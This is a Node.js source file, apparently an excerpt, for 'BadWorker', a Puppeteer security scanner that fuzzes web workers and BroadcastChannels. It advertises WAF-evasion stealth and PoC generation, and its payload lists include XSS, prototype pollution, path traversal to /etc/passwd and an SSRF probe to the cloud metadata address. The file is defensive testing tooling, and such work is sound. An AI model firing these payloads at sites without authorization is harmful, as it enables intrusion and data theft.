#!/usr/bin/env node

/**
 * ███████╗ █████╗ ██████╗     ██╗    ██╗ ██████╗ ██████╗ ██╗  ██╗███████╗██████╗ 
 * ██╔══██╗██╔══██╗██╔══██╗    ██║    ██║██╔═══██╗██╔══██╗██║ ██╔╝██╔════╝██╔══██╗
 * ██████╔╝███████║██║  ██║    ██║ █╗ ██║██║   ██║██████╔╝█████╔╝ █████╗  ██████╔╝
 * ██╔══██╗██╔══██║██║  ██║    ██║███╗██║██║   ██║██╔══██╗██╔═██╗ ██╔══╝  ██╔══██╗
 * ██████╔╝██║  ██║██████╔╝    ╚███╔███╔╝╚██████╔╝██║  ██║██║  ██╗███████╗██║  ██║
 * ╚═════╝ ╚═╝  ╚═╝╚═════╝      ╚══╝╚══╝  ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝
 * 
 * 🔥 ENTERPRISE ULTIMATE EDITION v3.9.10 🔥
 * + SharedWorker Hook | MessageChannel | BroadcastChannel
 * + AST listener-side detection | HTML Report | Latent score
 * + Unified scan() flow | Leak-safe browser handling
 * + Authenticated sessions (cookies / localStorage / Bearer token)
 * + Stealth mode via puppeteer-extra-plugin-stealth (WAF evasion)
 * + Taint Analysis (variable flow tracking: source → propagation → sink)
 * + PoC Generator (auto HTML exploit per finding, ready for bug bounty)
 * + Secret Scanner (API keys / tokens hardcoded in worker code)
 * + Multi-target queue: concurrency, rate limiting, retry, resume, summary report
 * + Taint: FunctionDeclaration params | nested destructuring | block scoping
 * + Runtime: postMessage logger | context-aware fuzzing
 * + DOM XSS Reverse Flow: property-descriptor-safe sink hooks + real-time console exfil
 */

// ── Stealth mode: tenta carregar puppeteer-extra; fallback para puppeteer padrão ──
let puppeteer;
let stealthAvailable = false;
try {
  const { default: puppeteerExtra } = await import('puppeteer-extra');
  const { default: StealthPlugin }  = await import('puppeteer-extra-plugin-stealth');
  puppeteerExtra.use(StealthPlugin());
  puppeteer       = puppeteerExtra;
  stealthAvailable = true;
} catch {
  // puppeteer-extra não instalado → usa puppeteer padrão sem stealth
  const mod = await import('puppeteer');
  puppeteer  = mod.default;
}

import { readFileSync, writeFileSync, mkdirSync, existsSync } from 'fs';
import { join, basename } from 'path';

// Tentativa de carregamento dinâmico para análise por AST (Fallback seguro)
let acorn = null;
let walk = null;
try {
  acorn = await import('acorn');
  walk = await import('acorn-walk');
} catch (e) {
  // Mantém nulo para acionar fallback baseado em RegEx
}

// ============================================================================
// COLORS & FORMATTING
// ============================================================================

const colors = {
  reset: '\x1b[0m',
  bright: '\x1b[1m',
  dim: '\x1b[2m',
  red: '\x1b[31m',
  green: '\x1b[32m',
  yellow: '\x1b[33m',
  blue: '\x1b[34m',
  magenta: '\x1b[35m',
  cyan: '\x1b[36m',
  white: '\x1b[37m',
  bgRed: '\x1b[41m',
  bgGreen: '\x1b[42m',
  bgYellow: '\x1b[43m'
};

const icons = {
  scan: '🔍', worker: '👷', vuln: '🔴', safe: '✅',
  warning: '⚠️', info: 'ℹ️', file: '📄', folder: '📁',
  target: '🎯', code: '💻', shield: '🛡️', rocket: '🚀',
  fire: '🔥', check: '✓', cross: '✗', arrow: '→',
  bullet: '•', stats: '📊', report: '📋', save: '💾',
  time: '⏱️', ghost: '👻', microscope: '🔬', dna: '🧬',
  bomb: '💣', star: '⭐', list: '📋', globe: '🌐'
};

function log(msg, color = 'reset', prefix = '') {
  const timestamp = new Date().toISOString().split('T')[1].split('.')[0];
  console.log(`${colors.dim}[${timestamp}]${colors.reset} ${prefix}${colors[color]}${msg}${colors.reset}`);
}

function banner() {
  console.clear();
  console.log('\n');
  log('███████╗ █████╗ ██████╗     ██╗    ██╗ ██████╗ ██████╗ ██╗  ██╗███████╗██████╗', 'cyan');
  log('██╔══██╗██╔══██╗██╔══██╗    ██║    ██║██╔═══██╗██╔══██╗██║ ██╔╝██╔════╝██╔══██╗', 'cyan');
  log('██████╔╝███████║██║  ██║    ██║ █╗ ██║██║   ██║██████╔╝█████╔╝ █████╗  ██████╔╝', 'cyan');
  log('██╔══██╗██╔══██║██║  ██║    ██║███╗██║██║   ██║██╔══██╗██╔═██╗ ██╔══╝  ██╔══██╗', 'cyan');
  log('██████╔╝██║  ██║██████╔╝    ╚███╔███╔╝╚██████╔╝██║  ██║██║  ██╗███████╗██║  ██║', 'cyan');
  log('╚═════╝ ╚═╝  ╚═╝╚═════╝      ╚══╝╚══╝  ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝', 'cyan');
  console.log('');
  log('🔥 ENTERPRISE ULTIMATE EDITION v3.9.10 🔥', 'bright');
  log('Runtime + Static + Blob + AST + SharedWorker + MessageChannel + BroadcastChannel', 'magenta');
  log('Auth + Stealth + Taint + PoC + Secrets + Multi-target + DOM XSS Reverse Flow', 'magenta');
  console.log('');
  log('⚠️  FOR AUTHORIZED SECURITY TESTING ONLY', 'yellow', `${icons.warning} `);
  console.log('\n' + '═'.repeat(80) + '\n');
}

class BadWorker {
  constructor(url, options = {}) {
    this.url = url;
    this.startTime = Date.now();
    this.options = {
      headless: options.headless !== false,
      timeout: options.timeout || 30000,
      waitTime: options.waitTime || 5000,
      outputDir: options.outputDir || './bad-worker-results',
      // Em modo multi-target, o orquestrador passa outputDir já resolvido por alvo.
      // Em modo single-target, usamos o valor acima diretamente.
      autoDownload: options.autoDownload !== false,
      deepScan: options.deepScan || false,
      staticAnalysis: options.staticAnalysis !== false,
      verbose: options.verbose !== false,
      // [FIX] timeout individual do fuzzing por payload (era fixo em 500ms internamente)
      fuzzTimeout: options.fuzzTimeout || 800,
      // [NEW] incluir todos os scripts JS, não só bundles com nome óbvio
      scanAllScripts: options.scanAllScripts || false,
      // [NEW] gerar relatório HTML além de JSON
      htmlReport: options.htmlReport !== false,
      // [NEW] gerar PoC HTML por finding exploitável
      generatePoc: options.generatePoc !== false,
      // [NEW] varrer código de workers por API keys / tokens hardcoded
      scanSecrets: options.scanSecrets !== false,

      // ── Sessão autenticada ──────────────────────────────────────────────────
      // cookies: array de objetos { name, value, domain, path?, secure?, httpOnly? }
      //          ou string com caminho para um arquivo JSON contendo esse array
      cookies: options.cookies || null,
      // localStorage: objeto { key: value, ... }
      //               ou string com caminho para arquivo JSON contendo esse objeto
      localStorageData: options.localStorageData || null,
      // authHeader: string 'Bearer <token>' injetada em toda requisição de rede
      authHeader: options.authHeader || null,

      // ── Stealth / WAF evasion ───────────────────────────────────────────────
      // stealth: true  → usa puppeteer-extra-plugin-stealth se disponível
      // stealth: false → puppeteer padrão (mais rápido, menos furtivo)
      stealth: options.stealth !== false
    };

    this.results = {
      scan_metadata: {
        tool: 'BadWorker Enterprise',
        version: '3.9.10',
        target: this.url,
        start_time: new Date().toISOString(),
        end_time: null,
        duration_ms: null,
        scan_mode: this.options.deepScan ? 'DEEP+AST' : (acorn ? 'AST+HYBRID' : 'REGEXP-FALLBACK'),
        stealth_active: false,   // preenchido em phase1 após confirmar disponibilidade
        auth_mode: 'none'        // preenchido em phase1 (cookies | localStorage | bearer | none)
      },
      workers: { active: [], latent: [], blob: [] },
      service_workers: [],
      // [NEW] shared_workers agora alimentado pelo hook injetado
      shared_workers: [],
      // [NEW] canais de mensagem detectados em runtime
      message_channels: [],
      broadcast_channels: [],
      sources: [],
      bundles: [],
      vulnerabilities: { active: [], latent: [], critical: [] },
      taint_findings: [],   // findings gerados exclusivamente pela taint analysis
      taint_fields: [],     // campos tainted extraídos (usados pelo fuzzer contextual)
      postmessage_log: [],  // interceptação em runtime de mensagens page↔worker
      dom_xss_findings: [], // DOM XSS confirmados em tempo real via sink hooks
      secret_findings: [],  // API keys / tokens hardcoded detectados
      // [NEW] Análise de CSP / worker-src e CORS dos scripts de workers
      csp_analysis: null,   // { raw_policies, effective_directive, tokens, findings }
      cors_findings: [],    // findings CORS por script de worker/bundle
      // [NEW] Resultados do fuzzing ativo de BroadcastChannels
      // { channel_name, payload_name, result, echo_detected, sig_confirmed, error, timestamp }
      broadcast_channel_findings: [],
      poc_files: [],        // lista de PoCs gerados { finding_id, path, cwe, severity }
      extracted_code: [],
      blob_workers: [],
      // [NEW] Análise de Service Workers: estática + inspeção de target
      sw_analysis: [],   // { url, scope, cache_keys, source_type, vulnerabilities, secrets, taint_findings, target_inspected }
      security_score: 100,
      risk_level: 'UNKNOWN'
    };
  }

  // ============================================================================
  // FUZZING ATIVO: INTERAÇÃO DINÂMICA (2.1 — Context-aware)
  // ============================================================================
  async executeActiveFuzzing(page) {
    log('═'.repeat(80), 'yellow');
    log('EXECUTANDO FUZZING ATIVO (DYNAMIC INTERACTION)', 'bright', `${icons.scan} `);
    log('═'.repeat(80), 'yellow');
    console.log('');

    const workerCount = await page.evaluate(() => {
      return window.__ACTIVE_WORKER_INSTANCES__ ? window.__ACTIVE_WORKER_INSTANCES__.length : 0;
    });

    if (workerCount === 0) {
      log('Nenhum Worker ativo encontrado para fuzzing dinâmico.', 'yellow', `${icons.warning} `);
      return;
    }

    log(`Encontrado(s) ${workerCount} Worker(s) ativo(s). Iniciando testes de robustez...`, 'cyan', `${icons.info} `);

    // Gera assinatura única para esta sessão de fuzzing.
    // Os hooks de DOM sink verificarão se o valor escrito contém essa string —
    // confirmando que o dado controlável pelo atacante chegou ao sink.
    const fuzzSig = `bw_pwned_${Date.now().toString(36)}_${Math.random().toString(36).slice(2, 8)}`;
    await page.evaluate((sig) => { window.__BW_FUZZ_SIG__ = sig; }, fuzzSig);
    log(`Assinatura de fuzzing: ${fuzzSig}`, 'dim', `  ${icons.arrow} `);

    // Payloads genéricos — baseline, sempre enviados
    const genericPayloads = [
      { name: 'Null',              value: null },
      { name: 'Empty Object',      value: {} },
      { name: 'Empty Array',       value: [] },
      { name: 'Malformed JSON',    value: '{"action": "test", ' },
      { name: 'Boundary Number',   value: 99999999999 },
      { name: 'Proto Pollution',   value: { __proto__: { polluted: true } } },
      { name: 'XSS String',        value: '<img src=x onerror=alert(1)>' },
      { name: 'Oversized String',  value: 'A'.repeat(100_000) },
      { name: 'Unicode Bomb',      value: '\u0000'.repeat(1000) },
      // Payload com assinatura — detecta se o worker ecoa o valor num sink de DOM
      { name: 'DOM XSS Probe',     value: `<img src=x onerror='/*${fuzzSig}*/'>` },
    ];

    // 2.1 — Payloads contextuais gerados a partir de:
    //   a) taint_fields: campos que o taint engine detectou como sources (e.data.X)
    //   b) postmessage_log: campos observados em mensagens reais interceptadas em runtime
    // Combinamos as duas fontes para máxima cobertura.
    const knownFields = new Set([
      ...this.results.taint_fields,
    ]);

    // Tenta ler campos do log (pode ainda estar vazio neste ponto se chamado antes da coleta)
    const logFields = await page.evaluate(() => {
      const log = window.__POSTMESSAGE_LOG__ || [];
      const fields = new Set();
      for (const msg of log) {
        if (msg.data && typeof msg.data === 'object' && !Array.isArray(msg.data)) {
          Object.keys(msg.data).forEach(k => fields.add(k));
        }
      }
      return [...fields];
    });
    logFields.forEach(f => knownFields.add(f));

    const contextualPayloads = [];
    if (knownFields.size > 0) {
      log(`Fuzzing contextual: ${knownFields.size} campo(s) observado(s) → gerando payloads dirigidos`, 'cyan', `  ${icons.dna} `);
      for (const field of knownFields) {
        contextualPayloads.push(
          { name: `{${field}: null}`,                   value: { [field]: null } },
          { name: `{${field}: path traversal}`,         value: { [field]: '../../../etc/passwd' } },
          { name: `{${field}: javascript:}`,            value: { [field]: 'javascript:alert(1)' } },
          { name: `{${field}: SSRF}`,                   value: { [field]: 'http://169.254.169.254/' } },
          { name: `{${field}: __proto__}`,              value: { [field]: '__proto__' } },
          { name: `{${field}: empty}`,                  value: { [field]: '' } },
          // Variante com assinatura — detecta DOM XSS reverso via fluxo worker→page→sink
          { name: `{${field}: DOM XSS probe}`,          value: { [field]: `<img src=x onerror='/*${fuzzSig}*/'/>` } },
          { name: `{${field}: sig plain}`,              value: { [field]: fuzzSig } },
        );
      }
    } else {
      log('Nenhum campo contextual detectado — usando apenas payloads genéricos.', 'dim', `  ${icons.info} `);
    }

    const allPayloads = [...genericPayloads, ...contextualPayloads];
    const fuzzTimeoutMs = this.options.fuzzTimeout;

    for (let i = 0; i < workerCount; i++) {
      log(`Testando Worker #${i} com ${allPayloads.length} payload(s)...`, 'cyan', `  ${icons.worker} `);

      for (const payload of allPayloads) {
        log(`Enviando: ${payload.name}`, 'dim', `    ${icons.arrow} `);

        const result = await page.evaluate(async (workerIndex, payloadValue, timeoutMs) => {
          return new Promise((resolve) => {
            const worker = window.__ACTIVE_WORKER_INSTANCES__[workerIndex];
            if (!worker) return resolve({ success: false, error: 'Worker instance missing' });

            let errorOccurred = null;
            const errorHandler = (err) => {
              errorOccurred = { message: err.message, filename: err.filename, lineno: err.lineno };
            };

            worker.addEventListener('error', errorHandler);
            try {
              worker.postMessage(payloadValue);
            } catch (jsError) {
              errorOccurred = { message: `Serialization Error: ${jsError.message}` };
            }
            setTimeout(() => {
              worker.removeEventListener('error', errorHandler);
              resolve(errorOccurred ? { success: false, error: errorOccurred } : { success: true });
            }, timeoutMs);
          });
        }, i, payload.value, fuzzTimeoutMs);

        if (!result.success) {
          log(`Falha [${payload.name}]: ${result.error?.message}`, 'red', `    ${icons.vuln} `);
          this.results.vulnerabilities.active.push({
            id: 'CWE-755',
            title: 'Exceção não tratada no Worker durante interação ativa',
            severity: 'MEDIUM', cvss: 5.0,
            description: `Worker #${i} falhou ao receber payload "${payload.name}".`,
            impact: 'DoS do Worker ou comportamento inconsistente da aplicação',
            cwe: 'CWE-755', owasp: 'A04:2021 – Insecure Design',
            pattern: `postMessage(${JSON.stringify(payload.value)?.substring(0, 80)})`,
            exploitable: true,
            contextual: contextualPayloads.includes(payload),
          });
        } else {
          log(`OK [${payload.name}]`, 'green', `    ${icons.safe} `);
        }
      }
    }
    console.log('');

    // ── Fuzzing de BroadcastChannels ─────────────────────────────────────────
    // Executado após o fuzzing de Workers para reusar os mesmos payloads
    // contextuais e a mesma assinatura da sessão (fuzzSig já propagado).
    await this._fuzzBroadcastChannels(page, allPayloads, fuzzSig, fuzzTimeoutMs);

    // ── Verificação ativa de Prototype Pollution ──────────────────────────────
    // Executada após todo o fuzzing ter terminado — o payload 'Proto Pollution'
    // ({ __proto__: { polluted: true }}) já foi enviado a todos os Workers e
    // BroadcastChannels. Agora verificamos se Object.prototype foi de fato
    // contaminado no escopo global da página.
    await this._checkPrototypePollution(page);
  }

  // ============================================================================
  // PROTOTYPE POLLUTION CHECKER
  // Verifica ativamente se Object.prototype foi contaminado após o fuzzing.
  //
  // Por que verificar depois e não durante:
  //   O payload { __proto__: { polluted: true } } passa por JSON round-trip antes
  //   de ser enviado via postMessage (structured clone), o que remove __proto__
  //   da maioria dos vetores. Mas se o worker fizer JSON.parse() do dado recebido
  //   sem usar Object.create(null) ou um parser seguro, a contaminação pode ocorrer
  //   no contexto do worker. Alguns workers propagam o resultado de volta para a
  //   página via postMessage, ou modificam objetos compartilhados via SharedArrayBuffer.
  //   A janela de observação (fuzzTimeoutMs × workerCount) garante tempo suficiente
  //   para que a propagação ocorra antes desta checagem.
  //
  // Três categorias de sondas:
  //   1. Propriedade sentinela   — 'polluted', enviada pelo payload genérico
  //   2. Override de built-in    — 'toString', 'hasOwnProperty', 'constructor'
  //      (gadgets usados em exploits reais de PP: lodash < 4.17.5, jquery < 3.4.0)
  //   3. Propriedade arbitrária  — 'isAdmin', 'isAuthenticated', 'role'
  //      (gadgets comuns em lógica de autorização client-side)
  // ============================================================================
  async _checkPrototypePollution(page) {
    log('─'.repeat(80), 'yellow');
    log('VERIFICAÇÃO DE PROTOTYPE POLLUTION', 'bright', `${icons.microscope} `);
    log('─'.repeat(80), 'yellow');

    const probes = [
      // Sentinela — a propriedade exata enviada pelo payload genérico
      { key: 'polluted',         critical: true  },
      // Overrides de built-ins — os mais comuns em gadgets de exploração real
      { key: 'toString',         critical: false },
      { key: 'hasOwnProperty',   critical: false },
      { key: 'constructor',      critical: false },
      // Gadgets de autorização client-side — alto impacto se poluídos
      { key: 'isAdmin',          critical: true  },
      { key: 'isAuthenticated',  critical: true  },
      { key: 'role',             critical: true  },
    ];

    // Executa todas as sondas num único evaluate para minimizar roundtrips
    const pollutionResult = await page.evaluate((probeList) => {
      const hits = [];

      // ── Fix A: substituir Object.prototype.hasOwnProperty() por
      // Object.getOwnPropertyDescriptor() para ler se uma propriedade existe
      // diretamente em Object.prototype.
      //
      // Problema original: Object.prototype.hasOwnProperty(probe.key) crasha com
      // "hasOwnProperty is not a function" se hasOwnProperty for um dos alvos
      // testados e já estiver poluído (ex: Object.prototype.hasOwnProperty = "foo").
      // getOwnPropertyDescriptor não usa a cadeia prototype — lê diretamente o
      // próprio objeto — portanto é imune a qualquer poluição da chain.
      //
      // ── Fix B: substituir a comparação de referência de built-in
      //   (onProto === Object.prototype.toString) por fingerprint estrutural
      //   (typeof fn === 'function' && fn.name === key).
      //
      // Problema original: se toString já estiver poluído com "POLLUTED", tanto
      // onProto quanto Object.prototype.toString retornam "POLLUTED" — a comparação
      // onProto === Object.prototype.toString fica true, isNativeBuiltin = true,
      // e o checker emite `continue` sem reportar a poluição (falso negativo).
      //
      // Fingerprint estrutural:
      //   - toString / hasOwnProperty / valueOf: typeof fn === 'function' && fn.name === key
      //   - constructor: typeof fn === 'function' && fn === Object
      //     (constructor nativo tem .name === 'Object', não 'constructor')
      //
      // Um valor poluído (string, número, arrow function sem nome) nunca passa
      // nesses testes, eliminando tanto o falso negativo quanto o falso positivo.

      const NATIVE_BUILTIN_CHECKS = {
        toString:       (v) => typeof v === 'function' && v.name === 'toString',
        hasOwnProperty: (v) => typeof v === 'function' && v.name === 'hasOwnProperty',
        constructor:    (v) => typeof v === 'function' && v === Object,
        valueOf:        (v) => typeof v === 'function' && v.name === 'valueOf',
      };

      for (const probe of probeList) {
        // Fix A: getOwnPropertyDescriptor — sem acesso via prototype chain,
        // portanto imune a hasOwnProperty poluído.
        const descriptor = Object.getOwnPropertyDescriptor(Object.prototype, probe.key);

        if (descriptor === undefined) {
          // Propriedade não existe em Object.prototype — íntegro para esta chave.
          continue;
        }

        // Lê o valor atual da propriedade diretamente do descriptor.
        // Para acessors (get/set sem value), usa get() se disponível.
        const onProto = descriptor.value !== undefined
          ? descriptor.value
          : (typeof descriptor.get === 'function' ? descriptor.get.call(Object.prototype) : undefined);

        // Fix B: verificar se o valor atual é o built-in nativo via fingerprint,
        // não via comparação de referência (que falha quando o próprio alvo está poluído).
        const nativeCheck = NATIVE_BUILTIN_CHECKS[probe.key];
        if (nativeCheck && nativeCheck(onProto)) {
          // Valor é o built-in nativo original — nenhuma poluição.
          continue;
        }

        // Chegou aqui: ou é uma propriedade nova (polluted, isAdmin, etc.)
        // ou é um built-in cujo valor foi sobrescrito por algo não-nativo.
        let value_preview;
        try {
          if (typeof onProto === 'function') value_preview = `[Function: ${onProto.name || 'anonymous'}]`;
          else value_preview = JSON.stringify(onProto)?.substring(0, 120) ?? String(onProto).substring(0, 120);
        } catch { value_preview = '[non-serializable]'; }

        hits.push({
          key:           probe.key,
          critical:      probe.critical,
          value_preview,
          on_prototype:  true,   // confirmado — getOwnPropertyDescriptor retornou descriptor
          via_empty_obj: ({})[probe.key] !== undefined,
        });
      }

      return hits;
    }, probes);

    if (pollutionResult.length === 0) {
      log('Object.prototype íntegro — nenhuma propriedade contaminada detectada.', 'green', `  ${icons.safe} `);
      console.log('');
      return;
    }

    log(`Prototype Pollution confirmada: ${pollutionResult.length} propriedade(s) contaminada(s)`, 'red', `  ${icons.bomb} `);

    for (const hit of pollutionResult) {
      const severity = hit.critical ? 'HIGH' : 'MEDIUM';
      const cvss     = hit.critical ? 8.1 : 5.9;

      log(`  [${severity}] Object.prototype.${hit.key} = ${hit.value_preview}`, 'red', `    ${icons.bullet} `);

      const finding = {
        id:           'CWE-1321',
        title:        `Prototype Pollution confirmada — Object.prototype.${hit.key} contaminado`,
        severity,
        cvss,
        cwe:          'CWE-1321',
        owasp:        'A03:2021 – Injection',
        description:  `A propriedade "${hit.key}" foi encontrada em Object.prototype após o fuzzing ativo. ` +
                      `Qualquer objeto literal criado na página herdará este valor, podendo alterar ` +
                      `o comportamento de bibliotecas e lógica de negócios que usam verificações do tipo ` +
                      `obj.${hit.key} sem hasOwnProperty().`,
        impact:       hit.critical
          ? `Propriedade de alto impacto — pode bypassar controles de autenticação/autorização ` +
            `(ex: isAdmin=true, role=admin) ou corromper comportamento de built-ins.`
          : `Propriedade de built-in sobrescrita — pode causar comportamento inesperado em código ` +
            `que depende de ${hit.key}() nativo (lodash, jQuery, etc.).`,
        polluted_key:  hit.key,
        value_preview: hit.value_preview,
        on_prototype:  hit.on_prototype,
        via_empty_obj: hit.via_empty_obj,
        analysis_type: 'RUNTIME-PP',
        status:        'ACTIVE',
        exploitable:   true,
        source_file:   '(runtime — page scope)',
        line:          0,
      };

      if (hit.critical) {
        this.results.vulnerabilities.critical.push(finding);
      } else {
        this.results.vulnerabilities.active.push(finding);
      }
    }

    console.log('');
  }

  // ============================================================================
  // BROADCASTCHANNEL FUZZER
  // Envia payloads para cada BroadcastChannel detectado e detecta processamento
  // inseguro por meio de duas fontes independentes e livres de falso positivo:
  //
  //   Fonte 1 — Sink hooks (DOM XSS):
  //     Os hooks de property descriptor (innerHTML, eval, document.write, etc.)
  //     instalados em phase1 emitem [BW_XSS_HIT] via console.warn quando o dado
  //     enviado chega a um sink de DOM. O listener page.on('console') captura em
  //     tempo real no processo Node.js. Essa é a evidência mais forte — confirma
  //     que o payload percorreu o fluxo app→DOM sem sanitização.
  //
  //   Fonte 2 — __BC_MESSAGE_LOG__ filtrado por saídas do app:
  //     O hook de inicialização (evaluateOnNewDocument) intercepta bc.postMessage()
  //     em cada instância criada pelo app, registrando apenas mensagens que o app
  //     deliberadamente enviou pelo canal (direction: 'sent-by-app'). Se após o
  //     envio do fuzzer uma dessas saídas contiver a assinatura, significa que o app
  //     recebeu o payload e o re-emitiu sem sanitização — evidência real de eco.
  //     O fuzzer NÃO cria instâncias de escuta próprias, e o log monitora saídas
  //     (bc.postMessage do app), não entradas (evento 'message'). Isso elimina dois
  //     vetores de falso positivo:
  //       (a) loopback direto: sendBc(fuzzer) → listenBc(fuzzer) — eliminado por
  //           não criar listenBc;
  //       (b) entrega spec-mandated: sendBc(fuzzer) → bc(app) via evento 'message'
  //           — eliminado por monitorar bc.postMessage() em vez de addEventListener.
  //
  //   Por que NÃO usamos listenBc próprio:
  //     HTML Living Standard §9.5 — BroadcastChannel.postMessage entrega a
  //     TODAS as outras instâncias ativas do mesmo canal na mesma origem, exceto
  //     a remetente. Com listenBc ≠ sendBc, o eco era garantido pela spec, não
  //     pelo comportamento do app — 100% de falso positivo estrutural.
  //
  // Dois tipos de achados possíveis neste método:
  //   1. CWE-346 ACTIVE  — canal descoberto e alcançável (sempre, por natureza da API)
  //   2. CWE-755 LOW     — erro de serialização ao postar (payload exótico rejeitado)
  //
  // BC-ECHO-SIG e BC-ECHO-OBSERVED são agora produzidos exclusivamente pela
  // análise do __BC_MESSAGE_LOG__ (Fonte 2), não por listenBc próprio.
  // DOM XSS confirmado via Fonte 1 é registrado em dom_xss_findings pelo listener
  // page.on('console') já existente em phase1 — sem duplicação aqui.
  // ============================================================================
  async _fuzzBroadcastChannels(page, payloads, fuzzSig, fuzzTimeoutMs) {
    // Lê metadados coletados pelo hook (nomes dos canais)
    const bcMeta = await page.evaluate(() => window.__BROADCAST_CHANNELS__ || []);

    if (bcMeta.length === 0) {
      log('Nenhum BroadcastChannel detectado — pulando BC fuzzing.', 'dim', `  ${icons.info} `);
      return;
    }

    log('─'.repeat(80), 'yellow');
    log(`BROADCASTCHANNEL FUZZING — ${bcMeta.length} canal(is) detectado(s)`, 'bright', `${icons.globe} `);
    log('─'.repeat(80), 'yellow');
    log(`Evidência de eco: apenas via __BC_MESSAGE_LOG__ (instâncias do app) + sink hooks`, 'dim', `  ${icons.info} `);
    console.log('');

    for (let ci = 0; ci < bcMeta.length; ci++) {
      const { name: channelName } = bcMeta[ci];
      log(`Canal [${ci}] "${channelName}" — enviando ${payloads.length} payload(s)...`, 'cyan', `  ${icons.bullet} `);

      // Registra finding base CWE-346: canal descoberto e acessível.
      // BroadcastChannel não possui isolamento de origem por design da spec —
      // qualquer contexto da mesma origem pode postar. Registrado uma vez por canal.
      this.results.broadcast_channel_findings.push({
        channel_name:  channelName,
        finding:       'BC-ACCESSIBLE',
        severity:      'MEDIUM',
        id:            'CWE-346',
        cvss:          5.3,
        cwe:           'CWE-346',
        owasp:         'A01:2021 – Broken Access Control',
        title:         `BroadcastChannel "${channelName}" aceita mensagens sem restrição de origem`,
        description:   `O canal "${channelName}" foi alcançado via fuzzing ativo. BroadcastChannel ` +
                       `não possui mecanismo de isolamento de origem — qualquer contexto da mesma ` +
                       `origem (tabs, iframes, SWs) pode postar e receber mensagens.`,
        impact:        'Qualquer frame/SW da mesma origem pode injetar dados no canal; ' +
                       'se o receptor não valida o conteúdo, vetor de injeção ativo.',
        status:        'ACTIVE',
        exploitable:   true,
        timestamp:     Date.now(),
      });

      for (const payload of payloads) {
        log(`  Enviando para "${channelName}": ${payload.name}`, 'dim', `    ${icons.arrow} `);

        // Serializa o valor do payload aqui (Node.js) antes de passar para o evaluate.
        // Payloads como { __proto__: ... } não são transferíveis via structured clone —
        // precisam ser serializados para JSON e reconstruídos dentro do evaluate.
        let transferableValue;
        try {
          // JSON round-trip limpa proto pollution e verifica serializabilidade
          transferableValue = JSON.parse(JSON.stringify(payload.value));
        } catch (e) {
          transferableValue = String(payload.value);
        }

        // ── Captura o cursor do __BC_MESSAGE_LOG__ ANTES do envio ─────────────
        // Usado após o timeout para identificar apenas as mensagens que chegaram
        // às instâncias do app DEPOIS do nosso payload — sem contaminação de
        // mensagens anteriores à sessão de fuzzing.
        const logCursorBefore = await page.evaluate(
          (ch) => (window.__BC_MESSAGE_LOG__ || [])
            .filter(m => m.channel === ch && m.direction === 'sent-by-app').length,
          channelName
        );

        // ── Envia o payload com uma única instância efêmera ───────────────────
        // Usa __ORIG_BC__ (construtor nativo salvo pelo hook) para não criar
        // entrada dupla em __BROADCAST_CHANNELS__ nem em __BROADCAST_CHANNEL_INSTANCES__.
        // Uma única instância: envia e fecha imediatamente. Sem listenBc próprio —
        // isso elimina o loopback garantido pela spec (HTML LS §9.5).
        let postError = null;
        try {
          postError = await page.evaluate((chName, payloadVal) => {
            try {
              const OrigBC = window.__ORIG_BC__ || BroadcastChannel;
              const sendBc = new OrigBC(chName);
              sendBc.postMessage(payloadVal);
              sendBc.close();
              return null;
            } catch (e) {
              return e.message;
            }
          }, channelName, transferableValue);
        } catch (puppeteerErr) {
          postError = puppeteerErr.message;
        }

        if (postError) {
          log(`  Erro ao postar [${payload.name}]: ${postError}`, 'red', `    ${icons.vuln} `);
          this.results.broadcast_channel_findings.push({
            channel_name:  channelName,
            payload_name:  payload.name,
            finding:       'BC-POST-ERROR',
            severity:      'LOW',
            id:            'CWE-755',
            error:         postError,
            timestamp:     Date.now(),
          });
          continue;
        }

        // ── Aguarda a janela de observação ────────────────────────────────────
        // Durante esse período os sink hooks (Fonte 1) emitem [BW_XSS_HIT] via
        // console.warn se o payload chegar a um sink de DOM — capturado pelo
        // listener page.on('console') já existente em phase1, sem ação aqui.
        await this.sleep(fuzzTimeoutMs);

        // ── Lê __BC_MESSAGE_LOG__ filtrado por saídas do app (Fonte 2) ──────────
        // Considera apenas entradas com direction === 'sent-by-app' que chegaram
        // DEPOIS do nosso envio (cursor). Essas entradas representam chamadas a
        // bc.postMessage() feitas pelo próprio app — o app recebeu o payload do
        // fuzzer e deliberadamente o re-emitiu. Entradas com direction 'received'
        // não existem mais no log (hook foi corrigido), mas o filtro explicita
        // a intenção para clareza e defesa em profundidade.
        const appEchoEntry = await page.evaluate((ch, cursorBefore, sig) => {
          const fullLog = (window.__BC_MESSAGE_LOG__ || [])
            .filter(m => m.channel === ch && m.direction === 'sent-by-app');
          // Mensagens novas: aquelas após o cursor capturado antes do envio
          const newEntries = fullLog.slice(cursorBefore);
          if (newEntries.length === 0) return null;

          // Procura a primeira entrada que contenha a assinatura do fuzzer
          const sigEntry = sig
            ? newEntries.find(m => {
                try { return JSON.stringify(m.data).includes(sig); } catch { return false; }
              })
            : null;

          // Retorna a entrada com assinatura se existir, senão a primeira nova
          const chosen = sigEntry || newEntries[0];
          let safeData;
          try { safeData = JSON.parse(JSON.stringify(chosen.data)); }
          catch { safeData = '[non-serializable]'; }

          return {
            data:          safeData,
            sig_confirmed: !!sigEntry,
            total_new:     newEntries.length,
          };
        }, channelName, logCursorBefore, fuzzSig);

        // ── Classifica o resultado (Fonte 2) ──────────────────────────────────
        if (appEchoEntry?.sig_confirmed) {
          // Uma instância do app recebeu e re-emitiu a assinatura do fuzzer.
          // Evidência real: o dado do atacante percorreu o canal e foi processado
          // por um listener do app sem sanitização.
          log(`  ECO CONFIRMADO [${payload.name}] — assinatura encontrada no log do app (canal "${channelName}")`, 'red', `    ${icons.bomb} `);
          this.results.broadcast_channel_findings.push({
            channel_name:  channelName,
            payload_name:  payload.name,
            finding:       'BC-ECHO-SIG',
            severity:      'HIGH',
            id:            'CWE-346',
            cvss:          7.5,
            cwe:           'CWE-346',
            owasp:         'A01:2021 – Broken Access Control',
            title:         `BroadcastChannel "${channelName}" — listener do app ecoou assinatura do fuzzer`,
            description:   `Uma instância de BroadcastChannel criada pelo app recebeu e re-emitiu ` +
                           `a assinatura de fuzzing (${fuzzSig.substring(0, 20)}…) pelo canal "${channelName}". ` +
                           `Confirmado via __BC_MESSAGE_LOG__ (instâncias do app), sem loopback do fuzzer.`,
            impact:        'Dado controlável pelo atacante foi processado por um listener real do app ' +
